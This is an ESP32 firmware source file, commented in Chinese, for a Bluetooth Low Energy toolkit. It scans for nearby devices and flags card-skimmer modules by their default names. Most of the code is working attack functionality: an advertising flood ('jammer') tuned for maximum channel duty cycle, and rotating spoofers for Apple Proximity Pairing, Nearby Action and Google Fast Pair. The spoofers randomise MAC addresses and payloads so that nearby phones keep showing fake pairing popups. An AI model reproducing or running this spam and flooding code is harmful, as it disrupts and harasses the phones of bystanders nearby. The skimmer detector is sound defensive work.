/**
 * @file div_ble.c
 * @brief BLE toolkit on NimBLE: passive scanner/sniffer, advertising jammer and
 *        Apple / AirTag advertisement spoofers.
 */
#include "div_ble.h"

#include <stdio.h>
#include <string.h>

#include "esp_heap_caps.h"
#include "esp_log.h"
#include "esp_random.h"
#include "esp_timer.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "host/ble_hs.h"
#include "host/util/util.h"
#include "nimble/nimble_port.h"
#include "os/os_mbuf.h"

#include "ble_time.h"

static const char *TAG = "DIV_BLE";

/* 64 台。24 在办公室够用，但商场、展会、地铁站几秒就塞满，
 * 之后新设备一律丢弃。每个条目约 40 字节，64 台约 2.5KB。 */
#define MAX_DEV 64

/* 设备多久没再出现就从列表里剔除（毫秒） */
#define DEV_STALE_MS 30000

static uint32_t now_ms(void)
{
    return (uint32_t)(esp_timer_get_time() / 1000);
}

static struct {
    bool inited;
    bool synced;
    uint8_t own_addr_type;

    bool scanning;
    bool scan_active;          /* 当前是不是主动扫描（发了扫描请求） */
    volatile uint32_t adv_total;
    div_ble_dev_t dev[MAX_DEV];
    volatile int dev_n;

    bool jamming;
    bool jam_ext;              /* 当前洪泛用的是扩展广播还是 legacy */
    bool spoofing;
    volatile bool spoof_dyn;   /* 动态轮播中 */
    int spam_kind;             /* 轮播用哪种载荷：Proximity Pairing / Nearby Action */
    volatile uint32_t adv_burst;  /* 已轮播几次（每次都是一台"新设备"） */
    TaskHandle_t dyn_task;
} S;

/* ───────────────────────── helpers ───────────────────────── */

static void adv_restart_later(void)
{
    /* NimBLE needs the advertising instance restarted after a completion. */
    if (!S.jamming && !S.spoofing) return;
    struct ble_gap_adv_params p = {0};
    p.conn_mode = BLE_GAP_CONN_MODE_NON;
    p.disc_mode = BLE_GAP_DISC_MODE_GEN;
    p.itvl_min = 0x20;
    p.itvl_max = 0x20;
    ble_gap_adv_start(S.own_addr_type, NULL, BLE_HS_FOREVER, &p, NULL, NULL);
}

/* 剔除超过 DEV_STALE_MS 没再出现的设备。
 * 不清的话，走过一趟的设备永远留在列表里，既占名额又误导判断。 */
static void dev_sweep(uint32_t ts)
{
    int dst = 0;
    for (int i = 0; i < S.dev_n; i++) {
        if (ts - S.dev[i].last_ms > DEV_STALE_MS) continue;
        if (dst != i) S.dev[dst] = S.dev[i];
        dst++;
    }
    S.dev_n = dst;
}

static int gap_cb(struct ble_gap_event *event, void *arg)
{
    (void)arg;
    switch (event->type) {
    case BLE_GAP_EVENT_DISC: {
        const struct ble_gap_disc_desc *d = &event->disc;
        const uint8_t *data = d->data;
        int len = d->length_data;
        if (data == NULL || len <= 0) return 0;

        S.adv_total++;
        uint32_t ts = now_ms();

        /* 每 512 个广播清一次陈旧设备。只在表满时才清是不够的 ——
         * 64 个名额很难填满，那样"30 秒没出现就消失"永远不会发生。 */
        if ((S.adv_total & 0x1FFu) == 0) dev_sweep(ts);

        char name[24] = {0};
        uint16_t company = 0;
        uint8_t apple_type = 0;

        int i = 0;
        while (i + 2 <= len) {
            uint8_t tlen = data[i];
            uint8_t type = data[i + 1];
            if (tlen == 0 || i + 2 + (int)(tlen - 1) > len) break;
            const uint8_t *val = data + i + 2;
            int vlen = tlen - 1;

            if ((type == 0x09 || type == 0x08) && vlen > 0) {
                int n = vlen < (int)sizeof(name) - 1 ? vlen : (int)sizeof(name) - 1;
                memcpy(name, val, n);
                name[n] = '\0';
            } else if (type == 0xFF && vlen >= 2) {
                company = (uint16_t)(val[0] | (val[1] << 8));
                if (company == 0x004C && vlen >= 3) {
                    apple_type = val[2];
                }
            }
            i += 1 + tlen;
        }

        /* de-duplicate by address, refresh rssi */
        for (int k = 0; k < S.dev_n; k++) {
            if (memcmp(S.dev[k].addr, d->addr.val, 6) == 0) {
                S.dev[k].rssi = d->rssi;
                S.dev[k].last_ms = ts;
                if (name[0]) {
                    size_t nl = strlen(name);
                    if (nl > sizeof(S.dev[k].name) - 1) nl = sizeof(S.dev[k].name) - 1;
                    memcpy(S.dev[k].name, name, nl);
                    S.dev[k].name[nl] = '\0';
                }
                S.dev[k].company = company;
                S.dev[k].apple_type = apple_type;
                return 0;
            }
        }
        /* 表满时先把已经离开的设备清掉，而不是直接丢掉新设备 */
        if (S.dev_n >= MAX_DEV) {
            dev_sweep(ts);
        }
        if (S.dev_n >= MAX_DEV) return 0;

        div_ble_dev_t *e = &S.dev[S.dev_n];
        memcpy(e->addr, d->addr.val, 6);
        e->rssi = d->rssi;
        e->last_ms = ts;
        memset(e->name, 0, sizeof(e->name));
        if (name[0]) {
            size_t nl = strlen(name);
            if (nl > sizeof(e->name) - 1) nl = sizeof(e->name) - 1;
            memcpy(e->name, name, nl);
            e->name[nl] = '\0';
        }
        e->company = company;
        e->apple_type = apple_type;
        S.dev_n++;
        return 0;
    }
    case BLE_GAP_EVENT_DISC_COMPLETE:
        S.scanning = false;
        return 0;
    case BLE_GAP_EVENT_ADV_COMPLETE:
        adv_restart_later();
        return 0;
    default:
        return 0;
    }
}

static bool wait_sync(uint32_t ms)
{
    uint32_t waited = 0;
    while (!ble_hs_synced()) {
        if (waited >= ms) return false;
        vTaskDelay(pdMS_TO_TICKS(20));
        waited += 20;
    }
    return true;
}

/* ───────────────────────── init ───────────────────────── */

bool div_ble_init(void)
{
    if (S.inited) return true;

    /* ble_time_init() owns the NimBLE host; the toolkit only borrows it. */
    if (!wait_sync(2000)) {
        ESP_LOGE(TAG, "BLE host not running (heap guard skipped it?)");
        return false;
    }

    if (ble_hs_id_infer_auto(0, &S.own_addr_type) != 0) {
        ESP_LOGE(TAG, "addr infer failed");
        return false;
    }

    ble_time_suspend();   /* we take the advertiser from here */
    S.inited = true;
    return true;
}

bool div_ble_ready(void) { return S.inited; }

/* ───────────────────────── scanner ───────────────────────── */

bool div_ble_scan_start_ex(bool active)
{
    if (!div_ble_init()) return false;
    if (S.scanning) {
        if (S.scan_active == active) return true;
        /* 换模式要重开扫描。ble_gap_disc_cancel() 是异步的，命令发出去
         * 到控制真正停下有一段间隙；紧接着 disc 会拿到 EBUSY。
         * 给一点时间并允许重试，否则按 ACTIVE 会直接报 BLE NOT AVAILABLE。 */
        ble_gap_disc_cancel();
        S.scanning = false;
    }

    S.dev_n = 0;
    S.adv_total = 0;
    S.scan_active = active;

    struct ble_gap_disc_params p = {0};
    /* 被动扫描收不到 scan response，很多设备的名字只在里面，
     * 于是显示成一串 MAC。主动扫描会发扫描请求，能拿到名字。 */
    p.passive = active ? 0 : 1;
    p.itvl = 0x50;
    p.window = 0x30;
    p.filter_duplicates = 0;

    /* 刚取消过的话控制可能还没完全停下，重试几次（EBUSY = 15） */
    int rc = 0;
    for (int attempt = 0; attempt < 5; attempt++) {
        rc = ble_gap_disc(S.own_addr_type, BLE_HS_FOREVER, &p, gap_cb, NULL);
        if (rc == 0) break;
        ESP_LOGW(TAG, "disc start rc=%d, retry", rc);
        vTaskDelay(pdMS_TO_TICKS(60));
    }
    if (rc != 0) {
        ESP_LOGE(TAG, "disc start failed rc=%d", rc);
        return false;
    }
    S.scanning = true;
    ESP_LOGW(TAG, "BLE scan started (%s)", active ? "active" : "passive");
    return true;
}

bool div_ble_scan_start(void) { return div_ble_scan_start_ex(false); }

void div_ble_scan_stop(void)
{
    if (!S.scanning) return;
    ble_gap_disc_cancel();
    S.scanning = false;
}

bool div_ble_scan_running(void) { return S.scanning; }
bool div_ble_scan_is_active(void) { return S.scan_active; }

int div_ble_scan_count(void) { return S.dev_n; }

uint32_t div_ble_adv_total(void) { return S.adv_total; }

int div_ble_scan_results(div_ble_dev_t *out, int max)
{
    /* 按信号强度从强到弱取前 max 个。
     * 原来是直接拷 dev[0..max-1]，也就是"最早发现的 max 个"——
     * 扫描几秒后列表就凝固了，之后更强、更近的设备永远显示不出来。 */
    static uint16_t idx[MAX_DEV];

    int n = S.dev_n;
    if (n > MAX_DEV) n = MAX_DEV;
    for (int i = 0; i < n; i++) idx[i] = (uint16_t)i;

    /* 插入排序，n ≤ 64，够用且不需要额外内存 */
    for (int i = 1; i < n; i++) {
        uint16_t v = idx[i];
        int8_t r = S.dev[v].rssi;
        int j = i - 1;
        while (j >= 0 && S.dev[idx[j]].rssi < r) {
            idx[j + 1] = idx[j];
            j--;
        }
        idx[j + 1] = v;
    }

    if (n > max) n = max;
    for (int i = 0; i < n; i++) out[i] = S.dev[idx[i]];
    return n;
}

/* 卡口 / ATM 侧录器的蓝牙特征。
 *
 * 真实案例里这类设备几乎清一色是**蓝牙串口模块**改的：HM-10、JDY-08/16、
 * CC2541（BLE），或者 HC-05/HC-06（经典蓝牙，部分双模模块也会在 BLE 里露出名字）。
 * 它们便宜、现成、自带串口透传，接在读卡器上就能把磁道数据吐出来。
 * 出厂默认名基本没人改，所以名字匹配是最靠谱的信号。
 *
 * 原来的判断是"Apple 连续性类型 + 没有名字"，那命中的是**所有 iPhone、
 * AirPods、Apple Watch** —— 满街手机全成了可疑设备，数字完全没参考价值。 */
static const char *const k_skimmer_names[] = {
    /* 只保留 **BLE** 模块。HC-05/HC-06 是经典蓝牙（BR/EDR），
     * BLE 扫描根本看不见它们，列在名单里只会造成"能检测到 HC-05"的错觉。 */
    "HM-10", "HM-11",        /* 最常见的 BLE 串口透传 */
    "JDY-",                  /* JDY-08 / JDY-16 等 BLE 模块 */
    "BT05", "AT-09",         /* HM-10 兼容克隆 */
    "CC2541",                /* TI BLE 芯片，模块常直接用它命名 */
    "HC-08",                 /* HC 系列里唯一走 BLE 的 */
};

bool div_ble_is_skimmer(const div_ble_dev_t *d)
{
    if (d == NULL) return false;

    /* 1) 出厂默认名 */
    if (d->name[0] != '\0') {
        for (size_t i = 0; i < sizeof(k_skimmer_names) / sizeof(k_skimmer_names[0]); i++) {
            if (strstr(d->name, k_skimmer_names[i]) != NULL) return true;
        }
    }

    /* 2) MAC 落在 HC-05/HC-06 模块最常用的 OUI 段（98:D3:xx）。
     *    地址是 val[0]=最低字节，所以 OUI 首字节在 addr[5]。
     *    注意：HC-05/06 是经典蓝牙，BLE 侧本来也看不到，这条只在
     *    双模模块同时广播时才有意义，保留作为兜底。 */
    if (d->addr[5] == 0x98 && d->addr[4] == 0xD3) return true;

    return false;
}

int div_ble_skimmers(void)
{
    int n = 0;
    for (int i = 0; i < S.dev_n; i++) {
        if (div_ble_is_skimmer(&S.dev[i])) n++;
    }
    return n;
}

/* ───────────────────────── advertiser ───────────────────────── */

/* 起一个 legacy 广播。
 *
 * conn/disc 的组合决定发出去的 PDU 类型（NimBLE 的 ble_gap_adv_type()）：
 *   NON + NON → ADV_NONCONN_IND  不可连接、不可扫描（AirTag 这类纯信标）
 *   NON + GEN → ADV_SCAN_IND     不可连接、可扫描
 *   UND + GEN → ADV_IND          可连接（AirPods 这类配对广播）
 *
 * 类型选错，对面就认不出来 —— iOS 的 AirPods 弹窗只在"可连接"时才会出现。 */
static bool adv_begin(const uint8_t *data, int len, uint8_t conn, uint8_t disc)
{
    if (ble_gap_adv_set_data(data, len) != 0) {
        ESP_LOGE(TAG, "adv set data failed");
        return false;
    }

    struct ble_gap_adv_params p = {0};
    p.conn_mode = conn;
    p.disc_mode = disc;
    p.itvl_min = 0x20;   /* 20 ms: fastest legacy interval */
    p.itvl_max = 0x20;

    int rc = ble_gap_adv_start(S.own_addr_type, NULL, BLE_HS_FOREVER, &p, gap_cb, NULL);
    if (rc != 0) {
        ESP_LOGE(TAG, "adv start rc=%d", rc);
        return false;
    }
    return true;
}

/* Apple 连续性广播。第一字节 0x1e = AD 长度 30，随后是
 * 0xff(厂商自定义) + 4c 00(Apple) + 类型字节 + 子长度 + 载荷。
 *
 * 类型字节：0x07 = Proximity Pairing（AirPods 配对，iOS 会弹窗）
 *           0x12 = Find My（AirTag）
 * 注意 "Nearby Action" 是 0x0F，不是这里用的任何一个。
 *
 * Proximity Pairing 不再用静态数组 —— 见下面 sour_apple_build()，
 * 静态载荷 iOS 只弹一次（按地址+内容去重）。 */

/* Apple Find My / AirTag style beacon (type 0x12).
 *
 * 注意：这一条**基本不会触发 iOS 提示**。
 * Find My 的载荷需要 2(类型长度) + 1(状态) + 28(P-224 压缩公钥) + 1(提示位) = 32 字节，
 * 超过 BLE 广播的 31 字节上限，苹果的做法是把一部分公钥塞进**广播地址**里
 * （AirTag 的"MAC"其实是公钥材料，不是真实 MAC）。
 * 我们用的是 ESP32 自己的地址，格式对不上，iOS 直接丢弃。
 * 要做对得伪造广播地址 + 生成合法曲线点，不是改字节能做到的。 */
static const uint8_t k_airtag[] = {
    0x1e, 0xff, 0x4c, 0x00, 0x12, 0x19, 0x10, 0xaa, 0xbb,
    0xcc, 0xdd, 0xee, 0xff, 0x11, 0x22, 0x33, 0x44,
    0x55, 0x66, 0x77, 0x88, 0x99, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
};

/* ── Proximity Pairing 动态载荷 ──
 *
 * 静态载荷只能骗 iOS 弹一次：它按（广播地址 + 载荷内容）去重，
 * 第二遍就认成"同一台设备"不再提示。
 * 解决办法是每次广播都换掉可变字段（状态 / 电量 / 加密载荷），
 * 让 iOS 每次都觉得是**一台新设备** —— 这也是 Flipper、Bruce 的做法。
 *
 * 前 6 字节（长度/厂商/Apple ID/类型/子长度）必须保持固定，
 * 那是协议头；0x19 之后才是可变的。
 */
static void sour_apple_build(uint8_t *b, int *out_len)
{
    static const uint8_t prefix[] = {0x1e, 0xff, 0x4c, 0x00, 0x07, 0x19};
    uint8_t *p = b;

    memcpy(p, prefix, sizeof(prefix));
    p += sizeof(prefix);

    *p++ = (uint8_t)(esp_random() & 0x7f);   /* 状态字节，随机 */
    *p++ = 0x0e; *p++ = 0x20;                /* 设备型号（AirPods Pro），固定 */

    /* 剩余 22 字节：电量 / 加密载荷，全随机 —— 每次都不一样才有"新设备"效果 */
    for (int i = 0; i < 22; i++) *p++ = (uint8_t)esp_random();

    *out_len = (int)(p - b);
}

/* ── Nearby Action (0x0F) ──
 *
 * iOS 里除 AirPods 之外的弹窗都走这条：Apple TV 设置、设备迁移、
 * Wi-Fi 密码共享、AirDrop 之类。载荷结构：
 *
 *   长度 / 0xFF / 4C 00 / 0x0F / 子长度 / Action Flags / Action Type / Auth Tag(3)
 *
 *   Action Flags 固定 0xC1；
 *   Action Type 决定弹哪种窗 —— 不同 iOS 版本对应关系不一样，所以轮着试；
 *   Auth Tag 名义上是认证字段，实际上苹果并不校验，填随机字节即可。
 */
static const uint8_t k_nearby_actions[] = {
    0x01, 0x02, 0x03, 0x05, 0x06, 0x09, 0x0B, 0x0D,
    0x0E, 0x0F, 0x10, 0x11, 0x13, 0x14, 0x18, 0x1B,
};

static void nearby_action_build(uint8_t *b, int *out_len, uint8_t action, bool long_form)
{
    b[0] = 0x1e;                       /* AD 长度 30 */
    b[1] = 0xff;                       /* 厂商自定义 */
    b[2] = 0x4c; b[3] = 0x00;          /* Apple */
    b[4] = 0x0f;                       /* Nearby Action */
    /* 子长度字段有两种流传说：0x19 表示"后面全部"，0x05 表示"只覆盖 flags+action+tag"。
     * 公开实现两种都有，所以轮播时交替发，哪种能弹就是哪种。 */
    b[5] = long_form ? 0x19 : 0x05;
    b[6] = 0xc1;                       /* Action Flags */
    b[7] = action;                     /* Action Type */
    b[8] = (uint8_t)esp_random();      /* Auth Tag，苹果不校验 */
    b[9] = (uint8_t)esp_random();
    b[10] = (uint8_t)esp_random();
    for (int i = 11; i < 31; i++) b[i] = 0x00;

    *out_len = 31;
}

/* Google Fast Pair 载荷（14 字节），对应 PortaPack Mayhem 的 "Android Spam"：
 *   03 03 2C FE                     完整 16-bit UUID 列表，0xFE2C
 *   06 16 2C FE <型号 3 字节>        服务数据
 *   02 0A <尾巴>                     TX Power，换一下就成了"另一台设备"
 * 型号在真实区间里递增，安卓会按型号显示对应的产品名。 */
static void fastpair_build(uint8_t *b, int *out_len, uint32_t n)
{
    uint32_t model = 0x000006u + n * 7u;   /* 步进 7，跳过连续型号 */

    b[0]  = 0x03; b[1]  = 0x03; b[2] = 0x2C; b[3] = 0xFE;
    b[4]  = 0x06; b[5]  = 0x16; b[6] = 0x2C; b[7] = 0xFE;
    b[8]  = (uint8_t)(model & 0xFF);
    b[9]  = (uint8_t)((model >> 8) & 0xFF);
    b[10] = (uint8_t)((model >> 16) & 0xFF);
    b[11] = 0x02; b[12] = 0x0A;
    b[13] = (uint8_t)(0xA8 + (n & 0x1F));

    *out_len = 14;
}

/* 轮播任务：每 400ms 换一份新载荷重起广播。
 * 重建必须是 stop → set_data → start，NimBLE 不接受广播中直接改数据。
 *
 * 每份载荷都换一个随机地址 —— 这是"看起来像很多台设备"的关键。
 * 手机按广播地址去重，地址不变的话，攒再多载荷在对面也只是一台设备。 */
static void spam_task(void *arg)
{
    (void)arg;
    uint8_t buf[31];
    uint8_t rnd[6];
    uint32_t n = 0;

    while (S.spoof_dyn) {
        int len = 31;
        uint8_t conn = BLE_GAP_CONN_MODE_UND;
        uint8_t disc = BLE_GAP_DISC_MODE_GEN;

        if (S.spam_kind == DIV_SPOOF_NEARBY) {
            uint8_t a = k_nearby_actions[n % (sizeof(k_nearby_actions) / sizeof(k_nearby_actions[0]))];
            /* 交替两种子长度写法，一次刷机把两个猜测都验掉 */
            nearby_action_build(buf, &len, a, (n & 1) != 0);
            /* 真实的 Apple nearby 广播是**不可连接**的 —— 之前错用了 ADV_IND */
            conn = BLE_GAP_CONN_MODE_NON;
            disc = BLE_GAP_DISC_MODE_NON;
        } else if (S.spam_kind == DIV_SPOOF_FASTPAIR) {
            fastpair_build(buf, &len, n);
            conn = BLE_GAP_CONN_MODE_NON;
            disc = BLE_GAP_DISC_MODE_NON;
        } else {
            sour_apple_build(buf, &len);
        }

        ble_gap_adv_stop();

        /* 换随机地址。
         *
         * 注意字节序：BLE 地址在 NimBLE 里是 val[0] = 最低字节，最高字节在 val[5]。
         * 静态随机地址要求**最高两 bit = 11**，所以要改的是 rnd[5]，不是 rnd[0]。
         * 之前把掩码打在 rnd[0] 上，控制器会判定地址不合法而拒收 ——
         * 结果每轮用的还是同一个 MAC，手机按地址去重，只弹一次就没了。 */
        esp_fill_random(rnd, 6);
        rnd[5] = (uint8_t)((rnd[5] & 0x3F) | 0xC0);

        S.own_addr_type = BLE_ADDR_RANDOM;
        int rc = ble_hs_id_set_rnd(rnd);
        if (rc != 0 && (n % 8) == 0) {
            ESP_LOGW(TAG, "set_rnd rc=%d -- MAC 没换，手机只会认一台", rc);
        }

        if (ble_gap_adv_set_data(buf, len) == 0) {
            struct ble_gap_adv_params p = {0};
            p.conn_mode = conn;
            p.disc_mode = disc;
            p.itvl_min = 0x20;
            p.itvl_max = 0x20;
            ble_gap_adv_start(S.own_addr_type, NULL, BLE_HS_FOREVER, &p, gap_cb, NULL);
        }

        S.adv_burst++;
        n++;
        vTaskDelay(pdMS_TO_TICKS(400));
    }

    S.dyn_task = NULL;
    vTaskDelete(NULL);
}

/* ───────────────────────── 广播洪泛 ─────────────────────────
 *
 * BLE 没有等价于 Wi-Fi esp_wifi_80211_tx() 的裸帧接口：控制器是闭源固件，
 * 只能通过 GAP API 让它"正常广播"。所以做不到把信道堵死，能做的是
 * 把**占空比**拉高：
 *
 *     占空比 = 单包空中时间 × 每秒包数 × 并发实例数
 *
 *   legacy 31 字节  ：0.5ms/包 → 20ms 一包 → 约 2.6%
 *   扩展 254 字节   ：2.2ms/包 → 20ms 一包 → 约 11%（单实例）
 *   4 实例并发      ：约 44%（三信道合计，每信道约 15%）
 *
 * 广播间隔下限是规范硬性规定的 20ms，改不了，所以只能靠"每包更大 + 更多实例"。
 */
#if CONFIG_BT_NIMBLE_EXT_ADV
#define JAM_EXT_LEN 254            /* 单包扩展 PDU 上限，不触发 AUX 链 */
static uint8_t s_jam_inst;

static void jam_fill(uint8_t *buf, int len)
{
    memset(buf, 0, (size_t)len);
    buf[0] = (uint8_t)(len - 1);   /* AD 长度字节 */
    buf[1] = 0xFF;                 /* 厂商自定义数据 */
    buf[2] = 0x59;                 /* 假厂商 ID */
    buf[3] = 0x00;
    for (int i = 4; i < len; i++) buf[i] = (uint8_t)esp_random();
}

static int jam_ext_start(void)
{
    /* 控制器对扩展广播数据有自己的上限，且没有公开的 Kconfig。
     *
     * 从 31 字节开始往上试，每次失败都 remove 掉实例保证状态干净。
     * 一旦某个长度被拒，更大的肯定也不行，直接停 —— 这样就分得清
     * "数据太长" 和 "控制器根本不接受扩展广播" 两种情况。 */
    static const uint16_t k_len[] = {31, 40, 64, 96, 128, 191, 254};

    uint8_t buf[JAM_EXT_LEN];
    int best = 0;
    int started = 0;

    ble_gap_ext_adv_clear();

    struct ble_gap_ext_adv_params p = {0};
    p.connectable   = 0;
    p.scannable     = 0;
    p.legacy_pdu    = 0;        /* 扩展 PDU 才允许超过 31 字节 */
    p.itvl_min      = 32;       /* 32 × 0.625ms = 20ms，规范下限 */
    p.itvl_max      = 32;
    p.own_addr_type = S.own_addr_type;
    p.channel_map   = 0x07;     /* 37 / 38 / 39 全用 */
    p.primary_phy   = BLE_HCI_LE_PHY_1M;
    p.secondary_phy = BLE_HCI_LE_PHY_1M;
    p.sid           = 0;

    /* ── 探测能用的最大长度 ── */
    for (size_t t = 0; t < sizeof(k_len) / sizeof(k_len[0]); t++) {
        if (ble_gap_ext_adv_configure(0, &p, NULL, gap_cb, NULL) != 0) break;

        jam_fill(buf, k_len[t]);

        struct os_mbuf *d = os_msys_get(k_len[t], 0);
        if (d == NULL) { ble_gap_ext_adv_remove(0); break; }
        os_mbuf_append(d, buf, k_len[t]);

        int rc = ble_gap_ext_adv_set_data(0, d);
        if (rc != 0) {
            os_mbuf_free_chain(d);
            ble_gap_ext_adv_remove(0);
            ESP_LOGW(TAG, "ext data %u B rc=%d", (unsigned)k_len[t], rc);
            break;
        }

        best = k_len[t];
        ble_gap_ext_adv_remove(0);   /* 记录后释放，继续试更大的 */
    }

    if (best == 0) {
        ble_gap_ext_adv_clear();
        ESP_LOGW(TAG, "controller refused ext adv data entirely");
        return 0;
    }

    ESP_LOGW(TAG, "ext adv payload = %d B", best);

    /* ── 按最佳长度真正起实例 ── */
    for (int i = 0; i < CONFIG_BT_NIMBLE_MAX_EXT_ADV_INSTANCES; i++) {
        p.sid = (uint8_t)i;
        if (ble_gap_ext_adv_configure((uint8_t)i, &p, NULL, gap_cb, NULL) != 0) break;

        jam_fill(buf, best);

        struct os_mbuf *d = os_msys_get(best, 0);
        if (d == NULL) break;
        os_mbuf_append(d, buf, best);

        if (ble_gap_ext_adv_set_data((uint8_t)i, d) != 0) {
            os_mbuf_free_chain(d);
            break;
        }
        if (ble_gap_ext_adv_start((uint8_t)i, 0, 0) != 0) break;

        started++;
    }

    s_jam_inst = (uint8_t)started;
    return started;
}
#endif

/* 计数器：按"启动时刻 + 间隔 × 实例数"估算。
 * NimBLE 的永续广播不会回调完成事件，所以没法逐包计数。 */
static uint32_t s_adv_start_us;
static uint8_t  s_adv_inst = 1;

static void adv_mark_start(uint8_t inst)
{
    s_adv_start_us = (uint32_t)esp_timer_get_time();
    s_adv_inst = inst ? inst : 1;
}

bool div_ble_jam_start(void)
{
    if (!div_ble_init()) return false;
    div_ble_stop_all();
    div_ble_init();

#if CONFIG_BT_NIMBLE_EXT_ADV
    int inst = jam_ext_start();
    if (inst > 0) {
        S.jamming = true;
        S.jam_ext = true;
        adv_mark_start((uint8_t)inst);
        ESP_LOGW(TAG, "adv flood: %d ext instances x 20ms x 254B", inst);
        return true;
    }
    ESP_LOGW(TAG, "ext adv unavailable, falling back to legacy");
#endif

    /* 回退：普通 31 字节广播 */
    uint8_t buf[31];
    memset(buf, 0, sizeof(buf));
    buf[0] = 0x1e;
    buf[1] = 0xff;
    buf[2] = 0x59;
    buf[3] = 0x00;
    for (int i = 4; i < 31; i++) buf[i] = (uint8_t)esp_random();

    /* 回退：普通 31 字节广播。用 NON/NON（ADV_NONCONN_IND）——
     * 不可连接也不可扫描，最不打扰正常设备。 */
    if (!adv_begin(buf, sizeof(buf), BLE_GAP_CONN_MODE_NON, BLE_GAP_DISC_MODE_NON)) {
        return false;
    }
    S.jamming = true;
    S.jam_ext = false;
    adv_mark_start(1);
    ESP_LOGW(TAG, "adv flood: legacy 20ms");
    return true;
}

void div_ble_jam_stop(void)
{
    if (!S.jamming) return;
    S.jamming = false;

    if (S.jam_ext) {
#if CONFIG_BT_NIMBLE_EXT_ADV
        for (int i = 0; i < s_jam_inst; i++) {
            ble_gap_ext_adv_stop((uint8_t)i);
        }
        s_jam_inst = 0;
#endif
        S.jam_ext = false;
    } else {
        ble_gap_adv_stop();
    }
}

bool div_ble_jam_running(void) { return S.jamming; }

uint32_t div_ble_adv_sent(void)
{
    if (!S.jamming && !S.spoofing) return 0;

    uint32_t us = (uint32_t)esp_timer_get_time() - s_adv_start_us;
    uint64_t events = (uint64_t)us / 20000ULL;   /* 每 20ms 一轮 */
    return (uint32_t)(events * s_adv_inst);
}

bool div_ble_spoof_start(div_spoof_kind_t kind)
{
    if (!div_ble_init()) return false;

    /* 先停掉正在跑的那一种 */
    if (S.spoofing) {
        div_ble_spoof_stop();
    } else {
        if (S.scanning) div_ble_scan_stop();
        if (S.jamming) div_ble_jam_stop();
    }

    if (kind == DIV_SPOOF_AIRTAG) {
        /* 静态 Find My 信标。基本不会被 iOS 识别 —— 原因见 k_airtag 的注释。
         * 保留它是为了演示载荷结构，别指望弹窗。 */
        if (!adv_begin(k_airtag, (int)sizeof(k_airtag),
                       BLE_GAP_CONN_MODE_NON, BLE_GAP_DISC_MODE_NON)) {
            return false;
        }
        S.spoofing = true;
        adv_mark_start(1);
        ESP_LOGW(TAG, "spoofer: FindMy beacon (static)");
        return true;
    }

    /* 两种弹窗都走动态轮播：每 400ms 一份新载荷 */
    S.spam_kind = (int)kind;
    S.adv_burst = 0;
    S.spoof_dyn = true;
    S.spoofing = true;
    adv_mark_start(1);

    if (xTaskCreate(spam_task, "ble_spam", 3072, NULL, 5, &S.dyn_task) != pdPASS) {
        S.spoof_dyn = false;
        S.spoofing = false;
        ESP_LOGE(TAG, "spam task create failed");
        return false;
    }

    ESP_LOGW(TAG, "spoofer: rotation started (kind %d)", (int)kind);
    return true;
}

void div_ble_spoof_stop(void)
{
    if (!S.spoofing) return;

    S.spoof_dyn = false;
    for (int i = 0; i < 40 && S.dyn_task != NULL; i++) {
        vTaskDelay(pdMS_TO_TICKS(10));
    }
    if (S.dyn_task != NULL) {
        vTaskDelete(S.dyn_task);
        S.dyn_task = NULL;
    }

    ble_gap_adv_stop();
    S.spoofing = false;
}

uint32_t div_ble_spoof_bursts(void) { return S.adv_burst; }

bool div_ble_spoof_running(void) { return S.spoofing; }

void div_ble_stop_all(void)
{
    if (S.scanning) div_ble_scan_stop();
    if (S.jamming) div_ble_jam_stop();
    if (S.spoofing) div_ble_spoof_stop();
    if (S.inited) {
        ble_time_resume();
        S.inited = false;
    }
}
